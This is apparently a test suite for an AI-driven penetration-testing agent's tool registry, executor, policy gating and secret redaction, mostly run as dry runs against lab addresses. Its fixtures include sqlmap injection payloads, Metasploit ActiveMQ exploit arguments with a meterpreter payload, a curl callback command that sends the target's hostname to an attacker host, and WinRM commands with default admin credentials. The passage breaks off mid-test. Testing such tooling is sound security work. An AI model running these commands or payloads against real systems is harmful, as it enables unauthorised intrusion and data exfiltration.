from pathlib import Path
from typing import Any
import json
import os
import pytest
import subprocess
import sys

from agent.core.executor import ToolExecutionError, ToolExecutor
from agent.core.executor import _failure_repair_guidance
from agent.core.models import Decision, PolicyDecision, Scope, ToolCall
from agent.core.parsers import parse_tool_output
from agent.core.policy import PolicyEngine
from agent.core.tool_arguments import normalize_tool_arguments
from agent.core import tool_discovery
from agent.core.tool_registry import ToolRegistry
from agent.storage.evidence import EvidenceStore
from agent.storage.session import SessionStore


def test_evidence_store_tool_artifacts_are_unique_and_indexed(tmp_path: Path) -> None:
    store = EvidenceStore(tmp_path / "runs", run_id="run")

    first = store.write_tool_artifact("nmap_service_scan", "stdout", "first")
    second = store.write_tool_artifact("nmap_service_scan", "stdout", "second")

    assert first != second
    assert first.read_text(encoding="utf-8") == "first"
    assert second.read_text(encoding="utf-8") == "second"
    index = [
        json.loads(line)
        for line in store.artifact_index_path.read_text(encoding="utf-8").splitlines()
        if line.strip()
    ]
    assert [item["sequence"] for item in index] == [1, 2]
    assert index[0]["path"] == str(first)
    assert index[1]["path"] == str(second)


def test_tool_registry_loads_and_exports_deepseek_schema() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")

    tool = registry.get("nmap_service_scan")
    fscan = registry.get("fscan_intranet_enum")
    dalfox = registry.get("dalfox_xss_scan")
    schemas = registry.to_deepseek_tools(phase="service_enumeration")

    assert tool.binary == "nmap"
    assert fscan.binary == "fscan"
    assert fscan.direct_execution_from_mode == "manual_review"
    assert "--silence" in (dalfox.policy or {}).get("command_template", ())
    assert "--silent" not in (dalfox.policy or {}).get("command_template", ())
    assert any(item["function"]["name"] == "nmap_service_scan" for item in schemas)
    assert any(item["function"]["name"] == "fscan_intranet_enum" for item in schemas)


def test_tool_schema_required_reason_is_not_duplicated() -> None:
    from agent.core.tool_registry import ToolSpec, _parameters_schema

    registry = ToolRegistry([])
    registry.register(
        ToolSpec(
            id="test_identity_read",
            binary="internal",
            category="test_identity",
            phases=("validation",),
            risk_level="low",
            timeout_seconds=30,
            input_schema={
                "label": "optional_text",
                "identity_id": "optional_string",
                "reason": "required_text",
            },
        )
    )
    schema = _parameters_schema(registry.get("test_identity_read"))
    required = schema["required"]
    assert required == ["reason"]
    assert len(required) == len(set(required))
    registry.validate_compiled_schemas()


def test_passive_discovery_adapters_registered_and_parsed() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    subfinder = registry.get("subfinder_passive")
    amass = registry.get("amass_passive")
    assert subfinder is not None and subfinder.binary == "subfinder"
    assert amass is not None and amass.binary == "amass"
    assert "asset_discovery" in subfinder.phases
    assert "asset_discovery" in amass.phases

    findings = parse_tool_output(
        "subfinder_passive",
        json.dumps({"host": "www.example.test"}) + "\n" + json.dumps({"host": "api.example.test"}),
    )
    assert [item.get("domain") for item in findings] == ["www.example.test", "api.example.test"]
    amass_findings = parse_tool_output(
        "amass_passive",
        json.dumps({"name": "mail.example.test", "type": "FQDN"}),
    )
    assert amass_findings[0]["domain"] == "mail.example.test"


def test_sqlmap_parser_surfaces_confirmed_injection_points() -> None:
    stdout = """
        ___
       __H__
 ___ ___[)]_____ ___ ___  {1.10.6#stable}

[INFO] testing URL 'http://target/vulnerabilities/sqli/?id=1&Submit=Submit'
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1' AND 8890=(SELECT (CASE WHEN (8890=8890) THEN 8890 ELSE 1 END))-- -

    Type: UNION query
    Title: Generic UNION query (NULL) - 2 columns
    Payload: id=1' UNION ALL SELECT NULL,NULL-- -
---
[INFO] the back-end DBMS is MySQL
"""
    findings = parse_tool_output("sqlmap_safe_probe", stdout, "")

    assert findings[0]["type"] == "sql_injection_validation"
    assert findings[0]["status"] == "confirmed"
    assert findings[0]["parameter"] == "id"
    assert findings[0]["method"] == "GET"
    assert findings[0]["dbms"] == "MySQL"
    assert findings[0]["techniques"] == ["boolean-based blind", "UNION query"]
    assert findings[0]["payloads"]
    assert "SQLmap confirmed 2 injection technique(s)" in findings[0]["summary"]


def test_tool_timeout_is_model_tunable_and_capped() -> None:
    from agent.core.executor import _effective_tool_timeout, _tool_max_timeout

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    nmap = registry.get("nmap_scan")
    katana = registry.get("katana_crawl")

    assert nmap.timeout_seconds == 600
    assert nmap.max_timeout_seconds == 3600
    assert _tool_max_timeout(nmap) == 3600
    assert _effective_tool_timeout(nmap, {}) == 600
    assert _effective_tool_timeout(nmap, {"timeout_seconds": 1200}) == 1200
    assert _effective_tool_timeout(nmap, {"timeout_seconds": 9999}) == 3600
    assert _effective_tool_timeout(nmap, {"timeout_seconds": 1}) == 1
    assert _effective_tool_timeout(nmap, {"timeout": 1500}) == 1500
    assert "timeout_seconds" in nmap.input_schema
    assert "timeout_seconds" in registry.parameters_schema("katana_crawl")["properties"]
    assert "timeout_seconds" not in katana.input_schema

    subfinder = registry.get("subfinder_passive")
    assert _tool_max_timeout(subfinder) == 1800


def test_burp_status_degrades_cleanly_when_disabled(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from agent.core.executor import ToolExecutor
    from agent.core.models import Decision, PolicyDecision, ToolCall

    monkeypatch.delenv("NETSEC_BURP_ENABLED", raising=False)
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("burp_status")
    store = EvidenceStore(tmp_path / "runs", run_id="burp-disabled")
    executor = ToolExecutor(store, dry_run=False)
    output = executor.execute(
        tool,
        PolicyDecision(
            decision=Decision.ALLOW,
            reasons=("test",),
            tool_call=ToolCall(tool_id=tool.id, arguments={"reason": "test"}),
        ),
    )

    assert output.status == "failed"
    assert output.parsed_findings[0]["failure_class"] == "burp_unavailable"
    assert "disabled" in output.summary


def test_burp_status_reports_success_with_fake_client(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from agent.core.executor import ToolExecutor
    from agent.core.models import Decision, PolicyDecision, ToolCall

    class FakeBurpClient:
        def __init__(self, **kwargs):
            self.kwargs = kwargs

        def status(self):
            return {"status": "ready", "version": "2024.1"}

    monkeypatch.setenv("NETSEC_BURP_ENABLED", "1")
    monkeypatch.setenv("NETSEC_BURP_BASE_URL", "http://127.0.0.1:1337")
    monkeypatch.setattr("agent.core.executor.BurpClient", FakeBurpClient)

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("burp_status")
    store = EvidenceStore(tmp_path / "runs", run_id="burp-enabled")
    executor = ToolExecutor(store, dry_run=False)
    output = executor.execute(
        tool,
        PolicyDecision(
            decision=Decision.ALLOW,
            reasons=("test",),
            tool_call=ToolCall(tool_id=tool.id, arguments={"reason": "test"}),
        ),
    )

    assert output.status == "success"
    assert '"version": "2024.1"' in output.stdout


def test_httpx_probe_disables_tech_detect_by_default_and_passes_timeout(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from agent.core.executor import _build_httpx_probe
    from agent.core import executor as executor_module

    monkeypatch.setattr(executor_module, "_httpx_tech_detect_model_missing", lambda: False)

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("httpx_probe")

    plan = _build_httpx_probe(
        tool,
        {"urls_or_hosts": ["https://example.test"], "timeout_seconds": 25},
    )
    assert "-td=false" in plan.argv
    assert "-timeout" in plan.argv
    assert "25" in plan.argv
    assert "-retries" in plan.argv

    plan_td = _build_httpx_probe(
        tool,
        {"urls_or_hosts": ["https://example.test"], "tech_detect": True},
    )
    assert "-td=true" in plan_td.argv


def test_amass_passive_streams_jsonl_to_dev_stdout() -> None:
    from agent.core.executor import _build_amass_passive

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("amass_passive")

    plan = _build_amass_passive(tool, {"domain": "example.test"})

    assert plan.argv[:4] == ["amass", "enum", "-passive", "-d"]
    assert plan.argv[-2:] == ["-json", "/dev/stdout"]


def test_tool_registry_requires_v2_document_schema(tmp_path: Path) -> None:
    registry_path = tmp_path / "tool-registry.yaml"
    registry_path.write_text(
        "tools:\n  - id: sample\n    binary: internal\n    phases: [validation]\n    risk_level: low\n    input_schema: {}\n",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="schema_version"):
        ToolRegistry.from_file(registry_path)


def test_tool_registry_rejects_duplicate_ids(tmp_path: Path) -> None:
    registry_path = tmp_path / "tool-registry.yaml"
    registry_path.write_text(
        "schema_version: netsec.tool_registry/2\n"
        "tools:\n"
        "  - &sample\n"
        "    id: sample\n"
        "    binary: internal\n"
        "    phases: [validation]\n"
        "    risk_level: low\n"
        "    input_schema: {}\n"
        "  - *sample\n",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="duplicate id"):
        ToolRegistry.from_file(registry_path)


def test_tool_registry_exports_strict_semantic_json_schema() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    schemas = {
        item["function"]["name"]: item["function"]
        for item in registry.to_deepseek_tools()
    }

    nmap = schemas["nmap_scan"]
    fscan = schemas["fscan_intranet_enum"]["parameters"]
    knowledge = schemas["knowledge_get_chunk"]["parameters"]
    curl = schemas["curl_http_probe"]["parameters"]
    assert nmap["parameters"]["additionalProperties"] is False
    assert nmap["parameters"]["properties"]["scan_profile"]["enum"] == [
        "host_discovery",
        "top_ports",
        "full_tcp",
        "udp_light",
        "service_version",
        "safe_scripts",
        "targeted_scripts",
    ]
    assert "Capability-level Nmap adapter" in nmap["description"]
    assert fscan["properties"]["password_ref"]["writeOnly"] is True
    assert fscan["properties"]["password_ref"]["x-sensitive"] is True
    assert {"source_id", "version", "chunk_id"}.issubset(knowledge["required"])
    assert "scan_profile" not in nmap["parameters"]["required"]
    assert nmap["parameters"]["properties"]["scan_profile"]["x-context-injectable"] is True
    # ``optional_object`` used to be exported as a JSON string.  The model then
    # followed the false schema and sent serialized JSON, while the executor
    # correctly required an object for multipart_file.
    assert curl["properties"]["multipart_file"]["type"] == "object"
    assert "name (or field)" in curl["properties"]["multipart_file"]["description"]


def test_metasploit_argument_normalizer_drops_bad_rhost_and_bind_lhost() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("metasploit_exploit")

    args = normalize_tool_arguments(
        tool,
        {
            "module": "exploit/multi/misc/example",
            "target": "192.168.78.130",
            "rport": 61616,
            "payload": "cmd/windows/http/x64/meterpreter/bind_tcp",
            "lhost": "0.0.0.0",
            "lport": "5555",
            "extra_options": {"RHOST": "0.0.0.0", "LHOST": "0.0.0.0", "LPORT": "5555"},
        },
    )

    assert args["target"] == "192.168.78.130"
    assert "lhost" not in args
    assert "RHOST" not in args["extra_options"]
    assert "LHOST" not in args["extra_options"]
    assert args["extra_options"]["LPORT"] == "5555"


def test_metasploit_exploit_normalizer_maps_top_level_cmd_to_extra_options() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("metasploit_exploit")

    args = normalize_tool_arguments(
        tool,
        {
            "module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604",
            "target": "192.168.78.130",
            "rport": 61616,
            "payload": "cmd/windows/generic",
            "cmd": r"cmd.exe /c curl.exe http://192.168.78.129:8000/l4-%COMPUTERNAME%",
            "srvhost": "192.168.78.129",
            "srvport": 9001,
            "lhost": "192.168.78.129",
            "lport": 4444,
        },
    )

    assert args["extra_options"]["CMD"].startswith("cmd.exe /c curl.exe")
    assert args["extra_options"]["SRVHOST"] == "192.168.78.129"
    assert args["extra_options"]["SRVPORT"] == 9001
    assert "LHOST" not in args["extra_options"]
    assert "LPORT" not in args["extra_options"]


def test_target_shell_command_infers_target_from_command() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("target_shell_command")

    args = normalize_tool_arguments(
        tool,
        {
            "command": "netexec winrm 192.168.78.130 -u admin -p pass -x whoami",
        },
    )

    assert args["target"] == "192.168.78.130"


def test_tool_registry_backfills_critical_builtin_tools_from_old_registry() -> None:
    registry = ToolRegistry.from_serialized(
        [
            {
                "id": "nmap_service_scan",
                "binary": "nmap",
                "category": "service_enumeration",
                "phases": ["service_enumeration"],
                "risk_level": "medium",
                "timeout_seconds": 120,
                "input_schema": {"target": "ip"},
            }
        ]
    )

    assert registry.has("kali_bash_exec")
    assert registry.has("kali_bash_status")
    assert registry.has("kali_bash_kill")
    assert registry.has("python_probe_runner")
    assert "rce_confirmation" in registry.get("python_probe_runner").phases
    assert registry.has("activemq_openwire_command_probe")
    assert "impact_validation" in registry.get("activemq_openwire_command_probe").phases
    assert registry.get("activemq_openwire_command_probe").visible_to_llm is False
    assert "activemq_openwire_command_probe" not in {tool.id for tool in registry.list(include_hidden=False)}


def test_tool_registry_marks_required_function_arguments() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    schemas = {
        item["function"]["name"]: item["function"]["parameters"]
        for item in registry.to_deepseek_tools()
    }

    assert "query" in schemas["metasploit_module_search"]["required"]
    assert "target" in schemas["smbclient_enum"]["required"]
    assert "module" in schemas["metasploit_check"]["required"]
    assert "target" in schemas["metasploit_check"]["required"]
    assert "target" in schemas["nmap_scan"]["required"]
    assert "command" in schemas["local_shell_command"]["required"]
    assert schemas["local_shell_command"]["properties"]["command"]["type"] == "string"
    assert schemas["metasploit_module_run"]["properties"]["options"]["type"] == "object"


def test_tool_registry_schema_marks_repairable_adapter_fields_optional() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    schemas = {
        item["function"]["name"]: item["function"]["parameters"]
        for item in registry.to_deepseek_tools()
    }

    assert "url" not in schemas["gobuster_content_discovery"]["required"]
    assert "wordlist" not in schemas["gobuster_content_discovery"]["required"]
    assert "url" not in schemas["feroxbuster_content_discovery"]["required"]
    assert "url_template" not in schemas["ffuf_content_discovery"]["required"]
    assert "urls_or_hosts" not in schemas["httpx_probe"]["required"]
    assert "scan_profile" not in schemas["nmap_scan"]["required"]


def test_executor_dry_run_does_not_execute(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("nmap_service_scan")
    call = ToolCall(tool_id=tool.id, arguments={"target": "192.168.78.130", "ports": ["80"]})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert output.command[:2] == ("nmap", "-p")
    assert "-oX" in output.command
    assert store.timeline_path.exists()


def test_nmap_service_scan_defaults_to_full_tcp_ports(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("nmap_service_scan")
    call = ToolCall(tool_id=tool.id, arguments={"target": "192.168.78.130"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    ports = output.command[output.command.index("-p") + 1]
    assert ports == "-"
    assert "--open" in output.command


def test_nmap_service_scan_respects_model_selected_ports(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("nmap_service_scan")
    call = ToolCall(tool_id=tool.id, arguments={"target": "192.168.78.130", "ports": ["80", "445"]})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert output.command[output.command.index("-p") + 1] == "80,445"
    assert "--open" not in output.command


def test_fscan_intranet_enum_exposes_default_capability_without_forced_nobr(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("fscan_intranet_enum")
    call = ToolCall(tool_id=tool.id, arguments={"target": "192.168.78.130", "ports": "80,445"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert output.command[:3] == ("fscan", "-h", "192.168.78.130")
    assert "-nobr" not in output.command
    assert "-json" in output.command
    assert "-p" in output.command
    assert output.command[output.command.index("-p") + 1] == "80,445"
    assert "-u" not in output.command


def test_fscan_disable_bruteforce_is_model_selected_not_forced(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("fscan_intranet_enum")
    call = ToolCall(tool_id=tool.id, arguments={"target": "192.168.78.130", "disable_bruteforce": True})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert "-nobr" in output.command


def test_fscan_credential_arguments_are_gated_not_disabled() -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("fscan_intranet_enum")
    call = ToolCall(tool_id=tool.id, arguments={"target": "192.168.78.130", "extra_args": ["-user", "admin", "-pwd", "secret"]})

    decision = PolicyEngine(Scope(allowed_hosts=("192.168.78.130",)), mode="manual_review").evaluate(tool, call)

    assert decision.decision == Decision.REQUIRE_CONFIRMATION
    assert any("credential/PoC-capable" in reason for reason in decision.reasons)


def test_fscan_advanced_arguments_execute_with_secret_redaction(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("fscan_intranet_enum")
    call = ToolCall(
        tool_id=tool.id,
        arguments={"target": "192.168.78.130", "extra_args": ["-user", "admin", "-pwd", "secret"]},
    )
    decision = PolicyDecision(Decision.ALLOW, ("confirmed",), call)
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert "-user" in output.command
    assert "-pwd" in output.command
    assert "secret" not in output.command
    assert output.request_arguments["extra_args"] == ["-user", "admin", "-pwd", "<redacted>"]


def test_fscan_structured_credential_arguments_map_to_fscan_flags_and_redact(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    tool = registry.get("fscan_intranet_enum")
    call = ToolCall(
        tool_id=tool.id,
        arguments={"target": "192.168.78.130", "username": "admin", "password": "secret", "ntlm_hash": "aad3b435"},
    )
    decision = PolicyDecision(Decision.ALLOW, ("confirmed",), call)
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert output.command[output.command.index("-user") + 1] == "admin"
    assert output.command[output.command.index("-pwd") + 1] == "<redacted>"
    assert output.command[output.command.index("-hash") + 1] == "<redacted>"
    assert output.request_arguments["password"] == "[REDACTED]"
    assert output.request_arguments["ntlm_hash"] == "[REDACTED]"


def test_fscan_parser_returns_candidates_not_successful_exploit() -> None:
    findings = parse_tool_output(
        "fscan_intranet_enum",
        '{"host":"192.168.78.130","port":445,"service":"smb","result":"CVE-2020-0796 vuln signal"}\n'
        "[+] http://192.168.78.130:8080 [200] title: demo\n",
    )

    assert any(item.get("type") == "service" and item.get("port") == 445 for item in findings)
    candidate = next(item for item in findings if item.get("type") == "vulnerability_candidate")
    assert candidate["status"] == "candidate"
    assert candidate["evidence_level"] == "candidate_signal"
    assert not any(item.get("type") == "target_command_result" and item.get("control_evidence") for item in findings)


def test_executor_builds_new_safe_adapters(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    cases = [
        ("httpx_probe", {"urls_or_hosts": ["192.168.78.130:80"], "probes": "-title"}),
        ("enum4linux_ng", {"target": "192.168.78.130", "auth_mode": "anonymous"}),
        ("nuclei_fingerprint", {"target": "http://192.168.78.130:8161/", "severity_allowlist": ["info", "low"]}),
        ("nuclei_safe_templates", {"target": "http://192.168.78.130:8161/", "severity_allowlist": ["info", "low"]}),
        ("metasploit_module_search", {"query": "activemq"}),
        ("metasploit_module_info", {"module": "exploit/multi/http/apache_activemq_..." }),
        ("metasploit_workspace_state", {}),
        ("metasploit_module_options", {"module": "exploit/multi/http/apache_activemq_..."}),
        ("metasploit_module_run", {"module": "auxiliary/scanner/http/title", "target": "192.168.78.130", "run_action": "check"}),
        ("metasploit_session_list", {}),
        ("metasploit_console_rpc", {"commands": ["use exploit/multi/misc/example", "set RHOSTS 192.168.78.130", "exploit -j"]}),
    ]

    for tool_id, arguments in cases:
        tool = registry.get(tool_id)
        call = ToolCall(tool_id=tool.id, arguments=arguments)
        decision = PolicyDecision(Decision.ALLOW, ("test",), call)
        output = executor.execute(tool, decision)
        assert output.status == "dry_run"
        assert output.command


def test_command_template_tools_are_executable_and_redact_secrets(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)

    ferox = registry.get("feroxbuster_content_discovery")
    ferox_output = executor.execute(
        ferox,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                ferox.id,
                {
                    "url": "http://192.168.78.130/",
                    "wordlist": "/usr/share/wordlists/dirb/common.txt",
                    "depth": 1,
                },
            ),
        ),
    )
    rdp = registry.get("xfreerdp_connect_check")
    rdp_output = executor.execute(
        rdp,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(rdp.id, {"target": "192.168.78.130", "username": "Administrator", "password_ref": "SuperSecret!"}),
        ),
    )

    assert ferox_output.status == "dry_run"
    assert ferox_output.command[:5] == (
        "feroxbuster",
        "-u",
        "http://192.168.78.130/",
        "-w",
        "/usr/share/wordlists/dirb/common.txt",
    )
    assert "--silent" in ferox_output.command
    assert "--json" in ferox_output.command
    assert "--depth" in ferox_output.command
    assert rdp_output.status == "dry_run"
    assert "SuperSecret!" not in rdp_output.command
    assert any("<redacted>" in item for item in rdp_output.command)


def test_content_discovery_adapters_accept_bounded_inline_wordlists(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    executor = ToolExecutor(EvidenceStore(tmp_path), dry_run=True, registry=registry)
    wordlist = ["login.php", "setup.php", "config/config.inc.php.bak"]

    for tool_id in (
        "feroxbuster_content_discovery",
        "dirsearch_content_discovery",
    ):
        tool = registry.get(tool_id)
        output = executor.execute(
            tool,
            PolicyDecision(
                Decision.ALLOW,
                ("test",),
                ToolCall(
                    tool.id,
                    {
                        "url": "http://target.test/",
                        "wordlist": wordlist,
                        **(
                            {"extensions": ["php", "bak"]}
                            if tool_id.startswith("dirsearch")
                            else {}
                        ),
                    },
                ),
            ),
        )

        assert output.status == "dry_run", output.stderr
        rendered = " ".join(output.command)
        assert "['login.php'" not in rendered
        assert "netsec-ffuf-wordlist" in rendered

    dirsearch = executor.execute(
        registry.get("dirsearch_content_discovery"),
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                "dirsearch_content_discovery",
                {
                    "url": "http://target.test/",
                    "wordlist": wordlist,
                    "extensions": ["php", ".bak"],
                },
            ),
        ),
    )
    assert "--format" not in dirsearch.command
    assert "-e" in dirsearch.command
    assert "php,bak" in dirsearch.command


def test_credential_candidate_query_returns_bounded_public_refs(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("credential_candidate_query")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"target": "192.168.78.130", "service": "smb", "include_defaults": True}),
        ),
    )

    assert output.status == "success"
    assert output.parsed_findings[0]["type"] == "credential_candidate_result"
    assert output.parsed_findings[0]["candidate_count"] >= 1
    assert "secret_material" not in output.parsed_findings[0]
    assert "password" not in output.parsed_findings[0]["candidates"][0]
    assert "windows_admin_admin" in output.stdout


def test_curl_http_probe_accepts_http_candidate_and_redacts(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("curl_http_probe")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "url": "http://192.168.78.130:8161/",
                    "credential_id": "http_admin_admin",
                    "service": "http",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert "--user" in output.command
    assert "admin:admin" not in output.command
    assert "admin:<redacted>" in output.command
    assert output.request_arguments["credential_id"] == "http_admin_admin"
    assert "password_ref" not in output.request_arguments


def test_curl_http_probe_attaches_request_host_to_proof_findings(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("curl_http_probe")
    call = ToolCall(tool_id=tool.id, arguments={"url": "http://192.168.78.130/proof.txt"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    def fake_run(*_args: Any, **_kwargs: Any) -> Any:
        class Result:
            returncode = 0
            stdout = "HTTP/1.1 200 OK\r\nContent-Length: 11\r\n\r\nPWNED proof\n"
            stderr = ""

        return Result()

    monkeypatch.setattr("agent.core.executor.shutil.which", lambda _binary: "/usr/bin/curl")
    monkeypatch.setattr("agent.core.executor.subprocess.run", fake_run)

    output = executor.execute(tool, decision)
    proof = next(item for item in output.parsed_findings if item.get("type") == "target_command_result")

    assert output.status == "success"
    assert proof["host"] == "192.168.78.130"
    assert proof["url"] == "http://192.168.78.130/proof.txt"


def test_windows_credential_tools_accept_candidate_ids_and_redact(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)

    netexec = registry.get("netexec_protocol_enum")
    netexec_output = executor.execute(
        netexec,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                netexec.id,
                {
                    "target": "192.168.78.130",
                    "protocol": "smb",
                    "credential_id": "windows_admin_admin",
                    "enumerate": "--shares",
                },
            ),
        ),
    )
    rdp = registry.get("xfreerdp_connect_check")
    rdp_output = executor.execute(
        rdp,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(rdp.id, {"target": "192.168.78.130", "credential_id": "windows_administrator_admin"}),
        ),
    )

    assert netexec_output.status == "dry_run"
    assert netexec_output.command[:4] == ("netexec", "smb", "192.168.78.130", "-u")
    assert "<redacted>" in netexec_output.command
    assert "admin" not in netexec_output.command[netexec_output.command.index("-p") + 1]
    assert rdp_output.status == "dry_run"
    assert "/u:Administrator" in rdp_output.command
    assert any(item == "/p:<redacted>" for item in rdp_output.command)


def test_netexec_winrm_one_shot_command_is_constructed_and_redacted(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("netexec_protocol_enum")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "target": "192.168.78.130",
                    "protocol": "winrm",
                    "credential_id": "windows_administrator_admin",
                    "command": "whoami && hostname",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert output.command[:3] == ("netexec", "winrm", "192.168.78.130")
    assert "-x" in output.command
    rendered_command = output.command[output.command.index("-x") + 1]
    assert "whoami" in rendered_command
    assert "hostname" in rendered_command
    assert "<redacted>" in output.command


def test_evil_winrm_command_uses_noninteractive_netexec_and_redacts(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)
    tool = registry.get("evil_winrm_connect_check")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "target": "192.168.78.130",
                    "credential_id": "windows_administrator_admin",
                    "command": "whoami",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert output.command[:3] == ("netexec", "winrm", "192.168.78.130")
    assert "-x" in output.command
    assert output.command[output.command.index("-x") + 1] == "whoami"
    assert "<redacted>" in output.command


def test_content_discovery_defaults_reduce_model_argument_failures(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True, registry=registry)

    gobuster = registry.get("gobuster_content_discovery")
    gobuster_output = executor.execute(
        gobuster,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(gobuster.id, {"target": "http://192.168.78.130/"}),
        ),
    )
    ferox = registry.get("feroxbuster_content_discovery")
    ferox_output = executor.execute(
        ferox,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(ferox.id, {"url": "http://192.168.78.130/"}),
        ),
    )

    assert gobuster_output.status == "dry_run"
    assert "-u" in gobuster_output.command
    assert "http://192.168.78.130/" in gobuster_output.command
    assert "/usr/share/wordlists/dirb/common.txt" in gobuster_output.command
    assert ferox_output.status == "dry_run"
    assert "--silent" in ferox_output.command
    assert "/usr/share/wordlists/dirb/common.txt" in ferox_output.command


def test_adapter_argument_normalization_handles_common_llm_variants(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from agent.core import executor as executor_module

